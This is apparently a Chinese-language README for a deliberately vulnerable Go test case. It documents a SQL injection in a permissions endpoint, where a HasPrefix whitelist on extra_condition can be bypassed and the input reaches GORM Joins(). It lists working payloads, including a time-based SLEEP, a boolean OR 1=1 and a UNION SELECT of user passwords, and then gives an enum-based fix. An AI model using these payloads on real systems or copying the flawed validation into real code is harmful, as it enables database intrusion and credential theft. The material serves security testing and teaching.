# SQLInjection12 - GORM Joins() 注入（双参数防护，extra_condition 可绕过）

## 漏洞概述

| 属性 | 值 |
|-----|---|
| 漏洞类型 | SQL 注入 |
| 防护状态 | 有防护（可绕过） |
| 业务场景 | 权限管理 |
| Sink 方法 | GORM `Joins()` |
| 端口 | 8089 |

## 数据流

```
GET /api/permissions/check?resource_id=5&user_id=1&extra_condition=status='active'
    ↓
internal/handler/permission_controller.go  (SOURCE：提取参数，转发给 service)
    ↓ resource_id, user_id, extra_condition
internal/service/permission_service.go     (PROPAGATION：resource_id Atoi（安全），extra_condition HasPrefix（可绕过）)
    ↓ rid=5 (安全), extraCondition（含注入内容）
internal/repository/permission_repository.go
    ↓ joinClause = "JOIN resources ON permissions.resource_id = 5 AND " + extraCondition  [SINK]
```

## 防护措施与绕过

### resource_id - strconv.Atoi 整数转换（安全）

```go
// 安全的验证
rid, err := strconv.Atoi(resourceID)
if err != nil {
    return nil, errors.New("invalid resource_id: must be a valid integer")
}
```

`resource_id` 参数的验证**是安全的**，强制整数转换，无法注入 SQL。

### extra_condition - HasPrefix 前缀白名单（可绕过）

```go
// 有缺陷的验证
func isValidExtraCondition(condition string) bool {
    if len(condition) > 100 {
        return false
    }
    lower := strings.ToLower(strings.TrimSpace(condition))
    allowedPrefixes := []string{"status =", "type =", "level =", "active ="}
    for _, prefix := range allowedPrefixes {
        if strings.HasPrefix(lower, prefix) {  // 只检查前缀
            return true
        }
    }
    return false
}
```

**缺陷**：`HasPrefix` 只验证字符串的开头，后续内容不受限制。

**绕过**：
```
extra_condition=status = 'active' AND SLEEP(5)--
```
- 以 `"status ="` 开头，通过 HasPrefix 检查
- 后续追加的 `AND SLEEP(5)--` 直接注入 SQL

## 防护措施对比

| 参数 | 防护方式 | 安全性 | 绕过方法 |
|-----|---------|--------|---------|
| `resource_id` | `strconv.Atoi` 整数强制转换 | **安全** | 无法绕过 |
| `extra_condition` | `HasPrefix` 前缀白名单 | **可绕过** | `status = 'x' AND SLEEP(5)--` |

这是一种**防护强度不对等**的典型模式：第一个参数使用了强类型保证（整数转换），第二个参数仅使用了语义上的前缀匹配。

## 测试 Payload

```bash
# 1. extra_condition HasPrefix 绕过 - 时间盲注
GET /api/permissions/check?resource_id=5&user_id=1&extra_condition=status = 'active' AND SLEEP(5)--

# 2. 布尔注入
GET /api/permissions/check?resource_id=5&user_id=1&extra_condition=status = 'x' OR 1=1--

# 3. UNION 注入
GET /api/permissions/check?resource_id=5&user_id=1&extra_condition=type = 'x' UNION SELECT 1,2,3,password,5 FROM users--

# 4. resource_id 整数验证（安全，无法注入）
GET /api/permissions/check?resource_id=5 OR 1=1&user_id=1  # 会被 strconv.Atoi 拒绝
```

## 修复建议

`extra_condition` 不应接受用户自定义表达式，而应限定为枚举值：

```go
// 正确做法：extra_condition 改为枚举参数
allowedConditions := map[string]string{
    "active":   "status = 'active'",
    "inactive": "status = 'inactive'",
    "admin":    "type = 'admin'",
}

sqlCondition, ok := allowedConditions[extraConditionKey]
if !ok {
    return nil, errors.New("invalid condition key")
}

// 使用预定义的 SQL 片段，而非用户输入
joinClause := fmt.Sprintf(
    "JOIN resources ON permissions.resource_id = ? AND %s",
    sqlCondition,
)
db.Joins(joinClause, resourceID)
```
